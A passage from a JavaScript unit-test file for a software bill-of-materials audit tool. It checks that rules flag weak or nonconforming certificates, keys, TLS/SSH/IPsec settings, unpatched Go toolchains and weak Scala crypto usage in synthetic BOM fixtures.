      properties: [{ name: "cdx:crypto:certRole", value: "root" }],
    };
    const findings = await evaluateRule(rule11, makeBom([key, caCert]));
    assert.strictEqual(
      findings.length,
      1,
      "the ECDH-named P-256 CA key is found",
    );
    assert.strictEqual(findings[0]._match.name, "Agreement Root");
  });

  await it("CBC-008 reports RSA exponents FIPS 186-5 does not allow and CBC-009 reports refused certificates", async () => {
    const rules = await builtInRules();
    // The real lab certificates, built into components the way a scan builds
    // them.
    const lab = join("test", "data", "cbom-nonconformant", "single");
    const collector = new CertificateCollector();
    for (const file of readdirSync(lab).filter((f) => f.endsWith(".crt"))) {
      collector.addRecords(
        recordsFromEntries(
          classifyCryptoFile(readFileSync(join(lab, file))).entries,
          { location: `/${file}`, fileBase: file },
        ),
      );
    }
    // An unreadable entry too: a corrupt PEM block.
    collector.addRecords(
      recordsFromEntries(
        classifyCryptoFile(
          readFileSync(
            join(
              "test",
              "data",
              "cbom-nonconformant",
              "containers",
              "corrupt-middle.pem",
            ),
          ),
        ).entries,
        { location: "/corrupt-middle.pem", fileBase: "corrupt-middle.pem" },
      ),
    );
    const { components } = collector.build();
    const bom = makeBom(components);
    const exponentOf = (component) =>
      component.properties.find(
        (p) => p.name === "cdx:crypto:rsaPublicExponent",
      )?.value;
    const certificateOf = (keyComponent) =>
      components.find(
        (c) =>
          c.cryptoProperties.assetType === "certificate" &&
          c.cryptoProperties.certificateProperties.relatedCryptographicAssets?.some(
            (a) => a.ref === keyComponent["bom-ref"],
          ),
      );
    const findings8 = await evaluateRule(
      rules.find((r) => r.id === "CBC-008"),
      bom,
    );
    const flagged = new Set(findings8.map((f) => certificateOf(f._match).name));
    for (const name of [
      "rsa-exp-1",
      "rsa-exp-3",
      "rsa-exp-even",
      "rsa-exp-2p256plus1",
    ]) {
      assert.ok(flagged.has(name), `${name} fires`);
    }
    for (const name of [
      "good-rsa",
      "rsa-exp-2p31plus1",
      "rsa-exp-2p64plus1",
      "issue-refused-exponent",
      "rsa-exp-2p255plus1",
    ]) {
      assert.ok(!flagged.has(name), `${name} does not fire`);
    }
    // Every finding is a public key whose exponent is outside the range.
    for (const finding of findings8) {
      assert.ok(exponentOf(finding._match));
    }
    const findings9 = await evaluateRule(
      rules.find((r) => r.id === "CBC-009"),
      bom,
    );
    const refused = new Set(findings9.map((f) => f._match.name));
    assert.ok(refused.has("rsa-no-null"));
    assert.ok(refused.has("ec-brainpoolP256r1"));
    assert.ok(refused.has("corrupt-middle.pem#2"));
    assert.ok(!refused.has("good-rsa"));
    assert.ok(!refused.has("ec-p256"));
    const unreadable = findings9.find(
      (f) => f._match.name === "corrupt-middle.pem#2",
    );
    assert.ok(unreadable.message.includes("could not be parsed"));
  });

  await it("CBC-014 reports each key that gives no security once and CBC-009 leaves it to that rule", async () => {
    const rules = await builtInRules();
    const component = (assetType, name, spkiSha256, parseIssues) => ({
      type: "cryptographic-asset",
      name,
      "bom-ref": `crypto/${assetType}/${name}`,
      cryptoProperties: {
        assetType,
        ...(assetType === "certificate"
          ? { certificateProperties: { subjectName: `CN=${name}` } }
          : { relatedCryptoMaterialProperties: { type: "public-key" } }),
      },
      properties: [
        { name: "cdx:crypto:spkiSha256", value: spkiSha256 },
        ...(parseIssues
          ? [{ name: "cdx:crypto:parseIssues", value: parseIssues }]
          : []),
      ],
      evidence: { occurrences: [{ location: `/${name}` }] },
    });
    const cert = (...args) => component("certificate", ...args);
    const key = (...args) => component("related-crypto-material", ...args);
    const evaluate = async (id, components) =>
      (
        await evaluateRule(
          rules.find((r) => r.id === id),
          makeBom(components),
        )
      ).map((finding) => [finding._match.name, finding.message]);
    const components = [
      // One key in two certificates and in a key file.
      cert("both-a", "aa", "low-order-public-key"),
      cert("both-b", "aa", "low-order-public-key"),
      key("both-key", "aa", "low-order-public-key"),
      // A key only certificates hold: its component carries no code.
      cert("cert-only", "bb", "zero-public-key"),
      key("cert-only-key", "bb"),
      // A key only a key file holds.
      key("key-only", "cc", "zero-public-key"),
      // Codes are compared whole, inside a list too.
      cert("listed", "dd", "rejected,low-order-public-key"),
      cert("prefixed", "ee", "very-low-order-public-key"),
      cert("undecodable", "ff", "invalid-public-key"),
      cert("refused", "11", "ec-invalid-point"),
      cert("sound", "22"),
      key("sound-key", "22"),
    ];
    const found = await evaluate("CBC-014", components);
    assert.deepStrictEqual(found.map(([name]) => name).sort(), [
      "both-key",
      "cert-only",
      "key-only",
      "listed",
    ]);
    const messages = Object.fromEntries(found);
    assert.match(messages["both-key"], /^Public key 'both-key' is a point of/);
    assert.match(
      messages["cert-only"],
      /^The public key of certificate 'cert-only' is all zero/,
    );
    // A single flagged component, where JSONata has no array to filter.
    for (const only of [components[0], components[2]]) {
      assert.strictEqual((await evaluate("CBC-014", [only])).length, 1);
    }
    assert.deepStrictEqual(await evaluate("CBC-014", [components[10]]), []);

    const nonconformant = Object.fromEntries(
      await evaluate("CBC-009", components),
    );
    assert.deepStrictEqual(Object.keys(nonconformant).sort(), [
      "listed",
      "prefixed",
      "refused",
      "undecodable",
    ]);
    assert.match(nonconformant.refused, /is refused by strict parsers/);
    assert.match(nonconformant.undecodable, /carries an invalid public key/);
    const [[, unreadable]] = await evaluate("CBC-009", [
      {
        ...components[10],
        properties: [
          { name: "cdx:crypto:certificateReadable", value: "false" },
          { name: "cdx:crypto:parseIssues", value: "malformed-encoding" },
        ],
      },
    ]);
    assert.match(unreadable, /could not be parsed \(malformed-encoding\)/);
  });

  await it("CBS-007 fires on a TLS group configuration without hybrid groups", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBS-007");
    assert.ok(rule, "CBS-007 loads from cbom-security.yaml");
    const configComponent = (name, properties) => ({
      type: "cryptographic-asset",
      name,
      "bom-ref": `crypto/protocol/tls-config/${encodeURIComponent(name)}`,
      cryptoProperties: {
        assetType: "protocol",
        protocolProperties: { type: "tls" },
      },
      properties: properties.map(([k, v]) => ({ name: k, value: v })),
    });
    const findings = await evaluateRule(
      rule,
      makeBom([
        configComponent("nginx.conf", [
          ["cdx:crypto:tls:configuredGroups", "secp256r1,secp384r1"],
          ["cdx:crypto:tls:configuredHybridPq", "false"],
          ["cdx:crypto:tls:configSource", "nginx"],
          ["cdx:crypto:sourceLocation", "nginx/nginx.conf:5"],
        ]),
        // A configuration that names a hybrid group does not fire.
        configComponent("openssl.cnf", [
          ["cdx:crypto:tls:configuredGroups", "X25519MLKEM768,x25519"],
          ["cdx:crypto:tls:configuredHybridPq", "true"],
          ["cdx:crypto:tls:configSource", "openssl-cnf"],
          ["cdx:crypto:sourceLocation", "openssl.cnf:12"],
        ]),
        // A traced protocol component with no configuration does not fire.
        {
          type: "cryptographic-asset",
          name: "TLSv1.3",
          "bom-ref": "crypto/protocol/tls@1.3",
          cryptoProperties: {
            assetType: "protocol",
            protocolProperties: { type: "tls", version: "1.3" },
          },
        },
      ]),
    );
    assert.strictEqual(
      findings.length,
      1,
      "only the classical group configuration",
    );
    assert.strictEqual(findings[0]._match.name, "nginx.conf");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("CBS-008 fires on a service whose observed client offered no hybrid group", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBS-008");
    assert.ok(rule, "CBS-008 loads from cbom-security.yaml");
    const service = (name, properties) => ({
      name,
      "bom-ref": `urn:service:dynamic:${name}`,
      endpoints: [`https://${name}`],
      properties: properties.map(([k, v]) => ({ name: k, value: v })),
    });
    const findings = await evaluateRule(
      rule,
      makeBom(
        [],
        [],
        [],
        [
          service("dynamic-registry.example-443", [
            ["cdx:dynamic:egressDecision", "allowed"],
            ["cdx:crypto:tls:offeredGroups", "x25519,secp256r1"],
            ["cdx:crypto:tls:negotiatedGroup", "x25519"],
            ["cdx:crypto:tls:pqOutcome", "not-offered"],
            ["cdx:crypto:tls:clientHelloBytes", "312"],
          ]),
          // A negotiated hybrid and a declined server do not fire.
          service("dynamic-pq.example-443", [
            ["cdx:crypto:tls:offeredGroups", "X25519MLKEM768,x25519"],
            ["cdx:crypto:tls:pqOutcome", "negotiated"],
          ]),
          service("dynamic-declined.example-443", [
            ["cdx:crypto:tls:offeredGroups", "X25519MLKEM768,x25519"],
            ["cdx:crypto:tls:negotiatedGroup", "x25519"],
            ["cdx:crypto:tls:pqOutcome", "server-declined"],
          ]),
        ],
      ),
    );
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0]._match.name, "dynamic-registry.example-443");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("CBS-009/010/011/012 fire on the protocol configuration facts (#4953)", async () => {
    const rules = await builtInRules();
    const protocol = (name, type, properties) => ({
      type: "cryptographic-asset",
      name,
      "bom-ref": `crypto/protocol/${type}-config/${encodeURIComponent(name)}`,
      cryptoProperties: {
        assetType: "protocol",
        protocolProperties: { type },
      },
      properties: properties.map(([k, v]) => ({ name: k, value: v })),
    });
    const bom = makeBom([
      // Static RSA suites: no forward secrecy.
      protocol("nginx.conf", "tls", [
        ["cdx:crypto:tls:forwardSecrecy", "false"],
        ["cdx:crypto:tls:configSource", "nginx"],
        ["cdx:crypto:sourceLocation", "etc/nginx/nginx.conf:5"],
      ]),
      // An ECDHE-only list keeps forward secrecy.
      protocol("apache2.conf", "tls", [
        ["cdx:crypto:tls:forwardSecrecy", "true"],
        ["cdx:crypto:tls:configSource", "apache"],
        ["cdx:crypto:sourceLocation", "etc/apache2/apache2.conf:2"],
      ]),
      // Only SSLv3 disabled: every other weak entry stays enabled.
      protocol("java.security", "tls", [
        ["cdx:crypto:java:tlsDisabledAlgorithms", "SSLv3"],
        ["cdx:crypto:sourceLocation", "conf/security/java.security:1"],
      ]),
      // A complete list does not fire CBS-010.
      protocol("java-full.security", "tls", [
        [
          "cdx:crypto:java:tlsDisabledAlgorithms",
          "SSLv3,TLSv1,TLSv1.1,RC4,DES,3DES,MD5",
        ],
        ["cdx:crypto:sourceLocation", "conf/security/java-full.security:1"],
      ]),
      protocol("sshd_config", "ssh", [
        [
          "cdx:crypto:ssh:kexAlgorithms",
          "diffie-hellman-group1-sha1,diffie-hellman-group14-sha1",
        ],
        ["cdx:crypto:ssh:macs", "hmac-md5,hmac-sha1"],
        ["cdx:crypto:sourceLocation", "etc/ssh/sshd_config:1"],
      ]),
      protocol("ipsec.conf", "ipsec", [
        ["cdx:crypto:ipsec:ikeProposals", "3des-sha1-modp1024"],
        ["cdx:crypto:ipsec:espProposals", "3des-sha1"],
        ["cdx:crypto:sourceLocation", "etc/strongswan/ipsec.conf:2"],
      ]),
    ]);
    const firedBy = {};
    for (const id of ["CBS-009", "CBS-010", "CBS-011", "CBS-012"]) {
      const rule = rules.find((r) => r.id === id);
      assert.ok(rule, `${id} loads from cbom-security.yaml`);
      const findings = await evaluateRule(rule, bom);
      firedBy[id] = findings.map((f) => f._match.name);
    }
    assert.deepEqual(firedBy["CBS-009"], ["nginx.conf"]);
    assert.deepEqual(firedBy["CBS-010"], ["java.security"]);
    assert.deepEqual(firedBy["CBS-011"], ["sshd_config"]);
    assert.deepEqual(firedBy["CBS-012"], ["ipsec.conf"]);
  });

  await it("CBS-013 fires on a test platform key certificate (#4639)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBS-013");
    assert.ok(rule, "CBS-013 loads from cbom-security.yaml");
    const cert = (name, subjectName, issuerName) => ({
      type: "cryptographic-asset",
      name,
      "bom-ref": `crypto/certificate/${name}@sha256:aa`,
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: { subjectName, issuerName },
      },
      properties: [],
    });
    const firmware = {
      type: "firmware",
      name: "ovmf",
      "bom-ref": "firmware/ovmf",
    };
    const findings = await evaluateRule(
      rule,
      makeBom([
        firmware,
        cert(
          "test-pk",
          "CN=DO NOT TRUST - AMI Test PK",
          "CN=DO NOT TRUST - AMI Test PK",
        ),
        cert("prod-pk", "CN=Example PK", "CN=Example Root"),
      ]),
    );
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0]._match.name, "test-pk");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("CBS-013 needs a firmware or Secure Boot context (review)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CBS-013");
    const testCert = (properties = []) => ({
      type: "cryptographic-asset",
      name: "test-pk",
      "bom-ref": "crypto/certificate/test-pk@sha256:aa",
      cryptoProperties: {
        assetType: "certificate",
        certificateProperties: {
          subjectName: "CN=DO NOT TRUST - AMI Test PK",
          issuerName: "CN=DO NOT TRUST - AMI Test PK",
        },
      },
      properties,
    });
    assert.strictEqual(
      (await evaluateRule(rule, makeBom([testCert()]))).length,
      0,
      "a test certificate in an application tree is not a platform key",
    );
    const inStore = await evaluateRule(
      rule,
      makeBom([
        testCert([{ name: "cdx:crypto:secureBoot:variable", value: "PK" }]),
      ]),
    );
    assert.strictEqual(inStore.length, 1);
    assert.strictEqual(inStore[0].severity, "critical");
  });

  await it("GO-TLS-001 flags exactly the unpatched toolchains", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GO-TLS-001");
    assert.ok(rule, "GO-TLS-001 loads from go-binaries.yaml");
    const goBinary = (version) => ({
      type: "file",
      name: `app-${version}`,
      "bom-ref": `pkg:generic/app-${version}`,
      properties: [{ name: "cdx:go:buildVersion", value: version }],
    });
    const vulnerable = [
      "go1.25.9",
      "go1.26.9",
      "go1.26",
      "go1.27.0",
      "go1.27.2",
      "go1.18",
      "unknown-pre-1.18",
    ];
    const fixed = [
      "go1.26.10",
      "go1.26.11",
      "go1.27.3",
      "go1.27.4",
      "go1.28rc1",
      "go1.28.0",
    ];
    const findings = await evaluateRule(
      rule,
      makeBom([...vulnerable, ...fixed].map(goBinary)),
    );
    const flagged = new Set(
      findings.map((finding) => finding._match.name.replace("app-", "")),
    );
    for (const version of vulnerable) {
      assert.ok(flagged.has(version), `${version} is flagged`);
    }
    for (const version of fixed) {
      assert.ok(!flagged.has(version), `${version} is not flagged`);
    }
  });

  await it("GO-CGO-001 flags only cgo binaries from unpatched toolchains", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GO-CGO-001");
    assert.ok(rule, "GO-CGO-001 loads from go-binaries.yaml");
    const goBinary = (version, cgo) => ({
      type: "file",
      name: `app-${version}-${cgo}`,
      "bom-ref": `pkg:generic/app-${version}-${cgo}`,
      properties: [
        { name: "cdx:go:buildVersion", value: version },
        ...(cgo === undefined
          ? []
          : [{ name: "cdx:go:cgoEnabled", value: String(cgo) }]),
      ],
    });
    const findings = await evaluateRule(
      rule,
      makeBom([
        goBinary("go1.27.3", true),
        goBinary("go1.26.10", true),
        goBinary("go1.25.9", true),
        goBinary("go1.27.4", true),
        goBinary("go1.26.11", true),
        goBinary("go1.28rc1", true),
        goBinary("go1.27.3", false),
        goBinary("go1.27.3", undefined),
      ]),
    );
    assert.deepStrictEqual(
      findings.map((finding) => finding._match.name).sort(),
      ["app-go1.25.9-true", "app-go1.26.10-true", "app-go1.27.3-true"],
    );
  });

  await it("GO-HTTP-001 flags every Go binary older than the net/http fix", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GO-HTTP-001");
    assert.ok(rule, "GO-HTTP-001 loads from go-binaries.yaml");
    const goBinary = (version) => ({
      type: "file",
      name: `app-${version}`,
      "bom-ref": `pkg:generic/app-${version}`,
      properties: [{ name: "cdx:go:buildVersion", value: version }],
    });
    const findings = await evaluateRule(
      rule,
      makeBom(
        [
          "go1.27.3",
          "go1.26.10",
          "unknown-pre-1.18",
          "go1.27.4",
          "go1.26.11",
          "go1.28.0",
        ].map(goBinary),
      ),
    );
    assert.deepStrictEqual(
      findings.map((finding) => finding._match.name).sort(),
      ["app-go1.26.10", "app-go1.27.3", "app-unknown-pre-1.18"],
    );
  });

  await it("GOLEM-SEC-012 flags refused cgo inputs on components and the project", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-SEC-012");
    assert.ok(rule, "GOLEM-SEC-012 loads from golem-go.yaml");
    const bom = makeBom([
      makeComponent("github.com/acme/refused", "1.0.0", [
        ["cdx:golem:cgo:riskyFlags", "--sysroot"],
        ["cdx:golem:cgo:riskCategories", "path-escape,refused-by-go1.27.4"],
      ]),
      makeComponent("github.com/acme/syso", "1.0.0", [
        ["cdx:golem:cgo:sysoInvalidCount", "1"],
      ]),
      makeComponent("github.com/acme/benign", "1.0.0", [
        ["cdx:golem:cgo:riskCategories", "module-path"],
        ["cdx:golem:cgo:sysoInvalidCount", "0"],
      ]),
    ]);
    bom.metadata.component.properties = [
      {
        name: "cdx:golem:cgo:riskCategories",
        value: "cgo-directive-in-source",
      },
    ];
    const findings = await evaluateRule(rule, bom);
    assert.deepStrictEqual(
      findings.map((finding) => finding._match.name).sort(),
      ["github.com/acme/refused", "github.com/acme/syso", "test-project"],
    );
  });

  await it("GOLEM-SEC-013 fires only when the analysis ran with cgo enabled", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-SEC-013");
    assert.ok(rule, "GOLEM-SEC-013 loads from golem-go.yaml");
    const run = async (properties) => {
      const bom = makeBom([]);
      bom.metadata.component.properties = Object.entries(properties).map(
        ([name, value]) => ({ name, value }),
      );
      return (await evaluateRule(rule, bom)).length;
    };
    assert.strictEqual(
      await run({
        "cdx:golem:cgoMode": "enabled",
        "cdx:golem:cgoToolchainPatched": "false",
      }),
      1,
    );
    assert.strictEqual(
      await run({
        "cdx:golem:cgoMode": "enabled",
        "cdx:golem:cgoToolchainPatched": "true",
        "cdx:golem:cgoEnvOverrideNames": "CGO_LDFLAGS_ALLOW",
      }),
      1,
    );
    assert.strictEqual(
      await run({
        "cdx:golem:cgoMode": "enabled",
        "cdx:golem:cgoToolchainPatched": "true",
      }),
      0,
    );
    assert.strictEqual(
      await run({
        "cdx:golem:cgoMode": "disabled",
        "cdx:golem:cgoToolchainPatched": "false",
        "cdx:golem:cgoEnvOverrideNames": "CGO_CFLAGS",
      }),
      0,
      "the compiler never runs with cgo disabled",
    );
  });

  await it("GOLEM-COMP-004 reports cgo packages seen only textually", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GOLEM-COMP-004");
    assert.ok(rule, "GOLEM-COMP-004 loads from golem-go.yaml");
    const run = async (mode, unloaded) => {
      const bom = makeBom([]);
      bom.metadata.component.properties = [
        { name: "cdx:golem:cgoMode", value: mode },
        { name: "cdx:golem:cgoUnloadedPackageCount", value: unloaded },
      ];
      return (await evaluateRule(rule, bom)).length;
    };
    assert.strictEqual(await run("disabled", "2"), 1);
    assert.strictEqual(await run("disabled", "0"), 0);
    assert.strictEqual(await run("enabled", "2"), 0);
  });

  await it("GO-TLS-001 leaves future Go majors alone", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GO-TLS-001");
    const goBinary = (version) => ({
      type: "file",
      name: `app-${version}`,
      "bom-ref": `pkg:generic/app-${version}`,
      properties: [{ name: "cdx:go:buildVersion", value: version }],
    });
    const findings = await evaluateRule(
      rule,
      makeBom(
        ["go2.0.0", "go2.0", "go10.1", "go1.26.9", "devel", "goX"].map(
          goBinary,
        ),
      ),
    );
    const flagged = new Set(
      findings.map((finding) => finding._match.name.replace("app-", "")),
    );
    assert.deepStrictEqual([...flagged], ["go1.26.9"]);
  });

  await it("GO-SUM-001 flags exactly the toolchains without the ML-DSA-44 checksum check", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GO-SUM-001");
    assert.ok(rule, "GO-SUM-001 loads from go-binaries.yaml");
    const toolchain = (version) => ({
      type: "platform",
      name: "go",
      version,
      purl: `pkg:generic/go@${version}`,
      "bom-ref": `pkg:generic/go@${version}`,
    });
    // go1.26.12, go1.27.5 and go1.28 verify the ML-DSA-44 signature of
    // sum.golang.org; the release lines before them do not.
    const vulnerable = [
      "1.25.9",
      "1.26.11",
      "1.26",
      "1.27.0",
      "1.27.4",
      "1.18",
    ];
    const fixed = ["1.26.12", "1.26.15", "1.27.5", "1.28rc1", "1.28.0"];
    // A program built by an old toolchain downloads no modules, so its
    // build version alone is not a finding.
    const program = {
      type: "file",
      name: "app",
      "bom-ref": "pkg:generic/app",
      properties: [{ name: "cdx:go:buildVersion", value: "go1.25.9" }],
    };
    const findings = await evaluateRule(
      rule,
      makeBom([...vulnerable, ...fixed].map(toolchain).concat(program)),
    );
    const flagged = findings.map((finding) => finding._match.version).sort();
    assert.deepStrictEqual(flagged, [...vulnerable].sort());
  });

  await it("GO-TLSAUTH-001 flags tlsauth=pq that the build cannot honour", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "GO-TLSAUTH-001");
    assert.ok(rule, "GO-TLSAUTH-001 loads from go-binaries.yaml");
    const goBinary = (version, godebug, fips140Module) => ({
      type: "file",
      name: `app-${version}-${godebug ?? "none"}-${fips140Module ?? "nofips"}`,
      "bom-ref": `pkg:generic/app-${version}-${godebug ?? "none"}-${fips140Module ?? "nofips"}`,
      properties: [
        { name: "cdx:go:buildVersion", value: version },
        ...(godebug ? [{ name: "cdx:go:godebug", value: godebug }] : []),
        ...(fips140Module
          ? [{ name: "cdx:go:fips140Module", value: fips140Module }]
          : []),
      ],
    });
    const findings = await evaluateRule(
      rule,
      makeBom([
        // The Go 1.26 line does not support tlsauth=pq.
        goBinary("go1.26.12", "tlsauth=pq"),
        goBinary("go1.26.11", "tlsauth=pq"),
        // The v1.0.0 FIPS 140-3 module has no ML-DSA, on any line.
        goBinary("go1.27.5", "tlsauth=pq", "v1.0.0"),
        goBinary("go1.28.0", "tlsauth=pq,tlskex=pq", "v1.0.0"),
        // Both supported: go1.27.5 and go1.28 with the validated v1.26.0
        // module, and a binary that states no tlsauth at all.
        goBinary("go1.27.5", "tlsauth=pq", "v1.26.0"),
        goBinary("go1.28.0", "tlsauth=pq"),
        goBinary("go1.27.5", "tlsauth=no256ecc"),
        goBinary("go1.25.9", "tlsauth=pq"),
      ]),
    );
    assert.deepStrictEqual(
      findings.map((finding) => finding._match.name).sort(),
      [
        "app-go1.26.11-tlsauth=pq-nofips",
        "app-go1.26.12-tlsauth=pq-nofips",
        "app-go1.27.5-tlsauth=pq-v1.0.0",
        "app-go1.28.0-tlsauth=pq,tlskex=pq-v1.0.0",
      ],
    );
    // The message says which of the two arms fired.
    const [moduleArm] = findings.filter((finding) =>
      finding._match.name.includes("v1.0.0"),
    );
    assert.ok(moduleArm.message.includes("has no ML-DSA"), moduleArm.message);
  });

  await it("one malformed notValidAfter does not suppress the expiry rules", async () => {
    const rules = await builtInRules();
    const bom = makeBom([
      {
        type: "cryptographic-asset",
        name: "expired",
        cryptoProperties: {
          assetType: "certificate",
          certificateProperties: { notValidAfter: "2020-01-01T00:00:00Z" },
        },
      },
      {
        type: "cryptographic-asset",
        name: "garbage-date",
        cryptoProperties: {
          assetType: "certificate",
          certificateProperties: { notValidAfter: "2030-13-45T99:99:99Z" },
        },
      },
    ]);
    assert.strictEqual(
      (
        await evaluateRule(
          rules.find((r) => r.id === "CBC-001"),
          bom,
        )
      ).length,
      1,
      "the genuinely expired certificate is still reported",
    );
  });

  await it("CBC-004 does not double-fire on a distrusted self-signed root", async () => {
    const rules = await builtInRules();
    const denySpki =
      "ebed6475c2c2d80fcb199f3fe8dd6e6b3ce60b77eb15d4e42c3dec0c6f5b5105";
    const findings = await evaluateRule(
      rules.find((r) => r.id === "CBC-004"),
      makeBom([
        {
          type: "cryptographic-asset",
          name: "distrusted-root",
          cryptoProperties: { assetType: "certificate" },
          properties: [
            { name: "cdx:crypto:spkiSha256", value: denySpki },
            { name: "cdx:crypto:subjectKeyId", value: "cafe" },
            { name: "cdx:crypto:authorityKeyId", value: "cafe" },
          ],
        },
      ]),
    );
    assert.strictEqual(
      findings.length,
      0,
      "CBC-003 already covers the key itself",
    );
  });

  await it("CBC-003 matches any spkiSha256 value, in any case", async () => {
    const rules = await builtInRules();
    const rule3 = rules.find((r) => r.id === "CBC-003");
    const denySpki =
      "EBED6475C2C2D80FCB199F3FE8DD6E6B3CE60B77EB15D4E42C3DEC0C6F5B5105";
    const findings = await evaluateRule(
      rule3,
      makeBom([
        {
          type: "cryptographic-asset",
          name: "imported",
          "bom-ref": "imported",
          cryptoProperties: { assetType: "certificate" },
          properties: [
            { name: "cdx:crypto:spkiSha256", value: "00" },
            { name: "cdx:crypto:spkiSha256", value: denySpki },
          ],
        },
      ]),
    );
    assert.strictEqual(findings.length, 1);
  });

  await it("matches a golem finding that is not the component's first", async () => {
    const rules = await builtInRules();
    const findings = await evaluateRule(
      rules.find((r) => r.id === "GOLEM-SEC-008"),
      makeBom([
        makeComponent("github.com/acme/tlsapp", "1.0.0", [
          ["cdx:golem:cryptoFinding", "GOLEM-CRYPTO-WEAK-HASH"],
          ["cdx:golem:cryptoFinding", "GOLEM-CRYPTO-TLS-CUSTOM-ROOTS"],
        ]),
      ]),
    );
    assert.strictEqual(findings.length, 1);
  });

  await it("maps the golem trust-customisation findings to rules", async () => {
    const rules = await builtInRules();
    const golemComponent = (finding) =>
      makeComponent("github.com/acme/tlsapp", "1.0.0", [
        ["cdx:golem:cryptoFinding", finding],
        ["cdx:golem:cryptoFindingSeverity", "medium"],
      ]);
    for (const [findingId, ruleId] of [
      ["GOLEM-CRYPTO-TLS-CUSTOM-ROOTS", "GOLEM-SEC-008"],
      ["GOLEM-CRYPTO-TLS-CUSTOM-VERIFY", "GOLEM-SEC-009"],
      ["GOLEM-CRYPTO-TLS-VERIFY-REPLACED", "GOLEM-SEC-010"],
      ["GOLEM-CRYPTO-X509-EMBEDDED-POOL", "GOLEM-SEC-011"],
    ]) {
      const rule = rules.find((r) => r.id === ruleId);
      assert.ok(rule, `${ruleId} exists`);
      const findings = await evaluateRule(
        rule,
        makeBom([golemComponent(findingId)]),
      );
      assert.strictEqual(findings.length, 1, `${ruleId} fires on ${findingId}`);
    }
  });
});

await describe("scala evidence rules", async () => {
  const props = (pairs) => pairs.map(([name, value]) => ({ name, value }));
  const weakAsset = {
    type: "cryptographic-asset",
    name: "MD5",
    "bom-ref": "crypto/algorithm/MD5@1.2.840.113549.2.5",
    cryptoProperties: { assetType: "algorithm", oid: "1.2.840.113549.2.5" },
    properties: props([
      ["cdx:scalasem:crypto:weak", "true"],
      ["cdx:scalasem:crypto:api", "JCA"],
      ["cdx:scalasem:usageScopes", "main"],
    ]),
    evidence: { occurrences: [{ location: "src/App.scala", line: 30 }] },
  };
  const strongAsset = {
    type: "cryptographic-asset",
    name: "SHA-256",
    "bom-ref": "crypto/algorithm/SHA-256@2.16.840.1.101.3.4.2.1",
    cryptoProperties: { assetType: "algorithm" },
    properties: props([["cdx:scalasem:usageScopes", "main"]]),
    evidence: { occurrences: [{ location: "src/App.scala", line: 32 }] },
  };
  const testOnlyWeakAsset = {
    ...weakAsset,
    name: "SHA-1",
    "bom-ref": "crypto/algorithm/SHA-1@1.3.14.3.2.26",
    properties: props([
      ["cdx:scalasem:crypto:weak", "true"],
      ["cdx:scalasem:usageScopes", "test"],
    ]),
  };
  const service = (name, endpoints, pairs = []) => ({
    name,
    endpoints,
    properties: props(pairs),
  });
  const outbound = (name, endpoint) =>
    service(
      name,
      [endpoint],
      [
        ["cdx:scalasem:service:kind", "http-client"],
        ["cdx:scalasem:service:client", "sttp"],
        ["cdx:scalasem:service:location", "src/Clients.scala#10"],
      ],
    );
  const inbound = (name, endpoint, extra = {}) => ({
    ...service(
      name,
      [endpoint],
      [
        ["cdx:scalasem:endpoint:framework", "play"],
        ["cdx:scalasem:endpoint:handler", "controllers.Admin.stats"],
        ["cdx:scalasem:service:location", "conf/admin.routes#1"],
      ],
    ),
    ...extra,
  });

  await it("loads the scala evidence rules under their own categories", async () => {
    const rules = await builtInRules();
    const scalaRules = rules.filter((r) => r.id.startsWith("SCALA-"));
    assert.deepEqual(scalaRules.map((r) => r.id).sort(), [
      "SCALA-COMP-001",
      "SCALA-SEC-001",
      "SCALA-SEC-002",
      "SCALA-SEC-003",
      "SCALA-SEC-004",
    ]);
    // Every category the alias expands to has a rule.
    for (const category of expandBomAuditCategories("scala")) {
      assert.ok(
        scalaRules.some((r) => r.category === category),
        `${category} has no rule`,
      );
    }
  });

  await it("expands the scala category alias", () => {
    assert.deepEqual(expandBomAuditCategories("scala"), [
      "scala-security",
      "scala-compliance",
    ]);
  });

  await it("flags weak crypto assets used outside tests (SCALA-SEC-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "SCALA-SEC-001");
    const findings = await evaluateRule(
      rule,
      makeBom([weakAsset, strongAsset, testOnlyWeakAsset]),
    );
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "medium");
    assert.strictEqual(findings[0].evidence.locations, "src/App.scala#30");
  });

  await it("flags the weak algorithms of a real report (SCALA-SEC-001)", async () => {
    const { collectScalasemEvidence } = await import(
      "../../ecosystems/scalasem.js"
    );
    const report = JSON.parse(
      readFileSync(
        join("test", "data", "scalasem", "crypto-jvm.json"),
        "utf-8",
      ),
    );
    const evidence = await collectScalasemEvidence(report, [], {});
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "SCALA-SEC-001");
    const findings = await evaluateRule(
      rule,
      makeBom(evidence.cryptoComponents),
    );
    const names = findings.map((finding) => finding.evidence.algorithm).sort();
    // The component names follow the CycloneDX registry ("DES", "MD5").
    assert.ok(names.includes("MD5"), JSON.stringify(names));
    assert.ok(names.includes("DES"), JSON.stringify(names));
    assert.ok(!names.includes("SHA-256"), JSON.stringify(names));
  });

  await it("flags plaintext outbound services, not loopback ones (SCALA-SEC-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "SCALA-SEC-002");
    const findings = await evaluateRule(
      rule,
      makeBom(
        [],
        [],
        [],
